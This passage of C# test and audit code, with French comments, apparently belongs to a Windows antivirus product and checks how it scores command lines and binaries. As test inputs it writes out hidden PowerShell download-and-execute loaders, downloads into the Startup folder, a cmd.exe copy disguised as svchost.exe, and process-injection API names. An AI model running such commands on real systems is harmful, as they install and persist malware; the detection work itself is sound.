        Script("téléchargement PowerShell banal", S("Invoke-Web", "Request ", web, "a.zip -OutFile C:\\Temp\\a.zip"), false, h => h is { Score: > 0 and < 50 }, "noté");
        // Labo 17/12 (#15) : fichier .bat qui télécharge un script, le confie à un 2e PowerShell sans fenêtre, puis l'efface.
        string loader = S("powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command \"iwr -UseBasicParsing '", web,
            "k.ps1' -OutFile \\\"$env:TEMP\\p.ps1\\\"; powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File \\\"$env:TEMP\\p.ps1\\\"; Remove-Item \\\"$env:TEMP\\p.ps1\\\" -Force\"");
        Script("script téléchargé, lancé sans fenêtre puis effacé", loader, false,
            h => h is { Id: "Script.DownloadRun", Score: >= 65 and < 80 }, "pause et décision (pas d'arrêt sur cette seule commande)");
        Script("script téléchargé puis lancé par powershell -File", S("Invoke-Web", "Request ", web, "outil.ps1 -OutFile C:\\Temp\\outil.ps1; powershell -File C:\\Temp\\outil.ps1"),
            false, h => h is { Id: "Script.DownloadRun", Score: 55 }, "pause et décision");
        // Labo 18/12 (#16) : fichiers téléchargés directement dans le dossier Démarrage (barres doublées), ou dans Public sans fenêtre.
        string hiddenGet = S("power", "shell.exe -WindowStyle Hidden -Command \"(New-Object System.Net.Web", "Client).Download", "File('", web, "a', '");
        Script("téléchargement rangé dans le dossier Démarrage", hiddenGet + "C:\\Users\\Bob\\AppData\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\Essai.bat')\"",
            false, h => h is { Id: "Script.DownloadStartup", Score: >= 80 }, "bloqué");
        Script("archive décompressée dans Public, sans fenêtre", hiddenGet + "C:\\Users\\Public\\\\Doc.zip'); [IO.Compression.ZipFile]::ExtractToDirectory('C:\\Users\\Public\\Doc.zip', 'C:\\Users\\Public\\Doc')\"",
            false, h => h is { Id: "Script.DownloadUnpack", Score: 60 }, "pause et décision");
        Script("consultation d'une page Web", S("Invoke-Web", "Request ", web, " | Select StatusCode"), false, h => h is null, "aucune remarque");
        Script("module qui définit une fonction de téléchargement", S("function Get-Outil { [CmdletBinding()] param($u) Invoke-Web", "Request $u -OutFile $env:TEMP\\a.exe }"),
            true, h => h is null or { Score: < 50 }, "jamais bloqué");

        // Copie d'un outil Windows sous le nom d'un processus système, écrite en PowerShell (chemin assemblé entre parenthèses).
        Blocked("copie déguisée (PowerShell)", ps, "\"powershell.exe\" & {copy \"$env:ComSpec\" ($env:TEMP + '\\svchost.exe')}", ps);
        Legit(ps, "\"powershell.exe\" -NoProfile -Command \"Copy-Item C:\\Windows\\System32\\notepad.exe C:\\Temp\\notepad.exe\"", ps);
        Legit(ps, "\"powershell.exe\" -NoProfile -Command \"Get-ChildItem C:\\Temp -Filter *.log | Remove-Item\"", ps);

        // Programme ou script ouvert directement depuis une archive (pièce jointe piégée) : vu, jamais bloqué.
        var zipped = CommandLineAnalyzer.Analyze(engine.Rules, cmd, "cmd.exe /c \"C:\\Users\\a\\AppData\\Local\\Temp\\Temp1_facture.zip\\facture.js\"", null);
        truth($"Script lancé depuis une archive ({zipped.Score})", zipped.Score is >= 30 and < 50, "vu, pas bloqué");
        Legit(@"C:\Program Files\7-Zip\7z.exe", "7z.exe x C:\\Users\\a\\Downloads\\outils.zip -oC:\\Users\\a\\outils");
        Legit(@"C:\Program Files\7-Zip\7zFM.exe", "\"C:\\Program Files\\7-Zip\\7zFM.exe\" \"C:\\Users\\a\\Downloads\\outils.zip\"");

        // Outils Sysinternals : leur nom n'est légitime que signé par Microsoft (vérifié au lancement).
        truth("Nom d'outil Sysinternals reconnu (accesschk64)", ToolAbuse.IsSysinternalsName(@"C:\Outils\accesschk64.exe"), "signature exigée");
        truth("Nom commun non concerné (strings.exe)", !ToolAbuse.IsSysinternalsName(@"C:\Outils\strings.exe"), "aucune exigence");

        // Injection de code : noms des fonctions écrits dans un programme (importées, ou résolues à la volée comme en Go).
        byte[] FakeProgram(params string[] names)
        {
            var bytes = new byte[20_000];
            bytes[0] = (byte)'M';
            bytes[1] = (byte)'Z';
            int at = 4_000;
            foreach (string n in names)
            {
                Encoding.ASCII.GetBytes(n).CopyTo(bytes, at);
                at += n.Length + 7;
            }

            return bytes;
        }

        static bool Has(ScanResult r, string prefix) => r.Findings.Any(f => f.RuleId.StartsWith(prefix, StringComparison.Ordinal));
        var remote = engine.ScanBuffer(FakeProgram(S("Virtual", "AllocEx"), S("Write", "ProcessMemory"), S("Create", "RemoteThread")), "outil.exe", options);
        truth($"Programme : fonctions d'injection à distance ({remote.Score})", Has(remote, "INJECT.REMOTE") && remote.Score < options.MaliciousThreshold,
            "vu, pas condamné à lui seul");
        var etw = engine.ScanBuffer(FakeProgram(S("Etwp", "CreateEtwThread")), "outil.exe", options);
        truth($"Programme : fonction interne de traçage détournée ({etw.Score})", Has(etw, "INJECT.ETWTHREAD"), "suspect");
        var ordinary = engine.ScanBuffer(FakeProgram(S("Virtual", "Alloc"), S("Create", "Thread"), S("Write", "File"), S("Uuid", "FromStringA")), "outil.exe", options);
        truth($"Programme ordinaire (mémoire, threads, fichiers, identifiants) ({ordinary.Score})", !Has(ordinary, "INJECT."), "aucune remarque");

        // Fichier de test EICAR : une menace quand c'est LE fichier, pas quand un programme en cite le texte.
        string eicar = S(@"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
        byte[] pe = new byte[20_000];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        Encoding.ASCII.GetBytes(eicar).CopyTo(pe, 12_000);
        var quoted = engine.ScanBuffer(pe, "bibliotheque.dll", options);
        truth($"Bibliothèque qui cite le texte EICAR ({quoted.Score})", quoted.Verdict == Verdict.Clean, "ignorée (faux positif corrigé)");

        // Premier thread d'un programme tout juste lancé : c'est Windows qui le démarre, pas une injection.
        truth("Discernement : démarrage normal d'un programme fils", Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, false), "pas une injection");
        truth("Discernement : thread créé par un autre programme", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 200, false), "injection étudiée");
        truth("Discernement : thread démarrant hors de tout fichier", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, true), "injection étudiée");
        // 15/12 (labo) : un démarrage normal examiné avec retard (file d'examen chargée) passait pour une injection dans conhost.exe.
        var bornAt = new DateTime(2026, 12, 15, 19, 19, 0, DateTimeKind.Utc);
        truth("Discernement : démarrage examiné 40 s plus tard = toujours un démarrage", Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddSeconds(1), bornAt),
            "l'âge se mesure à l'heure de l'événement, pas à celle de l'examen");
        truth("Discernement : thread créé 2 min après le démarrage = étudié", !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt),
            "un thread tardif dans un autre programme reste un indice");
        // 16/12 (labo, Rempart 0.6.0) : cmd.exe → conhost.exe et msiexec → msiexec mis en pause. L'heure des événements du noyau
        // s'écartait de celle du système (VM remise à l'heure) : un premier thread tout neuf paraissait vieux.
        var now = bornAt.AddSeconds(2);
        truth("Discernement : horloge des événements décalée de 2 h = toujours un démarrage",
            Behavior.BehaviorJudge.IsFreshTarget(now.AddHours(2), now, bornAt, bornAt), "l'heure de réception et l'heure de Windows suffisent");
        truth("Discernement : numéro de processus réutilisé (ancien lancement noté) = toujours un démarrage",
            Behavior.BehaviorJudge.IsFreshTarget(now.AddHours(2), now, bornAt.AddHours(-3), bornAt), "l'heure de création donnée par Windows fait foi");
        truth("Discernement : vrai thread tardif, toutes horloges d'accord = étudié",
            !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt.AddMinutes(2), bornAt, bornAt), "un thread tardif reste un indice");
        truth("Discernement : vrai thread tardif, heure de Windows inconnue = étudié",
            !Behavior.BehaviorJudge.IsFreshTarget(bornAt.AddMinutes(2), bornAt.AddMinutes(2), bornAt, null), "un thread tardif reste un indice");

        // Forteresse
        truth("Forteresse : droits verrouillés du service", !SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)"),
            "personne ne peut arrêter");
        truth("Forteresse : droits élargis repérés", SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)"), "verrou à reposer");
        truth("Forteresse : droits élargis repérés (masque)", SelfDefense.Citadel.BroadAdmin("D:(A;;0xf01ff;;;BA)"), "verrou à reposer");
        // Le service refuse l'ordre d'arrêt mais reste prévenu de l'extinction de Windows (construit ici sans être lancé).
        using (var host = Microsoft.Extensions.Hosting.Host.CreateApplicationBuilder().Build())
        using (var life = Microsoft.Extensions.DependencyInjection.ActivatorUtilities.CreateInstance<SelfDefense.FortressLifetime>(host.Services))
        {
            truth("Forteresse : ordre d'arrêt refusé, extinction acceptée", !life.CanStop && life.CanShutdown, "service verrouillé");
        }

        var strong = new AppSettings();
        var weak = strong.Clone();
        weak.Shields[ShieldIds.Process] = false;
        var louder = strong.Clone();
        louder.Notifications = !louder.Notifications;
        truth("Forteresse : désactiver un bouclier affaiblit la protection", SelfDefense.Citadel.Weakens(strong, weak), "code exigé");
        truth("Forteresse : changer les notifications n'affaiblit rien", !SelfDefense.Citadel.Weakens(strong, louder), "pas de code");
    }

    /// <summary>
    /// Audit « lignes de commande » : juge toutes les commandes réelles de ce PC (programmes en cours, démarrages, tâches,
    /// services) pour vérifier l'absence de faux positifs. Lecture seule.
    /// </summary>
    public static int CommandAudit(ScanEngine engine)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var options = new ScanOptions();
        var commands = new List<(string Origin, string Image, string Command, string? Parent)>();
        var processes = Native.ProcessNative.Snapshot();
        var images = processes.ToDictionary(p => p.Pid, p => Native.ProcessNative.GetImagePath(p.Pid));
        foreach (var p in processes)
        {
            if (images[p.Pid] is { } image && Native.ProcessNative.GetCommandLine(p.Pid) is { Length: > 0 } line)
            {
                commands.Add(("en cours", image, line, images.GetValueOrDefault(p.ParentPid)));
            }
        }

        foreach (var change in Shields.PersistenceShield.CurrentEntries())
        {
            if (change.NewData is { Length: > 3 } data)
            {
                commands.Add(("démarrage", ImageOf(data), data, null));
            }
        }

        using (var services = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Services"))
        {
            foreach (string name in services?.GetSubKeyNames() ?? Array.Empty<string>())
            {
                using var key = services!.OpenSubKey(name);
                if (key?.GetValue("ImagePath") is string path && path.Length > 3)
                {
                    commands.Add(("service " + name, ImageOf(path), path, Sys + "services.exe"));
                }
            }
        }

        int noted = 0, suspicious = 0, blocked = 0;
        foreach (var (origin, image, command, parent) in commands.DistinctBy(c => (c.Image, c.Command)))
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            if (a.ToolFinding is null && a.Score < options.SuspiciousThreshold)
            {
                continue;
            }

            string level = a.Score >= options.MaliciousThreshold ? "BLOQUÉ" : a.Score >= options.SuspiciousThreshold ? "SUSPECT" : "noté";
            _ = level switch { "BLOQUÉ" => blocked++, "SUSPECT" => suspicious++, _ => noted++ };
            Console.WriteLine($"[{level,-7}] {a.Score,3}  ({origin}) {(command.Length > 160 ? command[..160] + "…" : command)}");
            foreach (var f in a.Findings)
            {
                Console.WriteLine($"               · {f}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{commands.Count} commande(s) examinée(s) : {noted} notée(s), {suspicious} suspecte(s), {blocked} qui serai(en)t bloquée(s).");
        return blocked + suspicious > 0 ? 1 : 0;
    }

    private static string ImageOf(string command)
    {
        var parts = ToolAbuse.Split(Environment.ExpandEnvironmentVariables(command));
        return parts.Count > 0 ? parts[0] : command;
    }
}
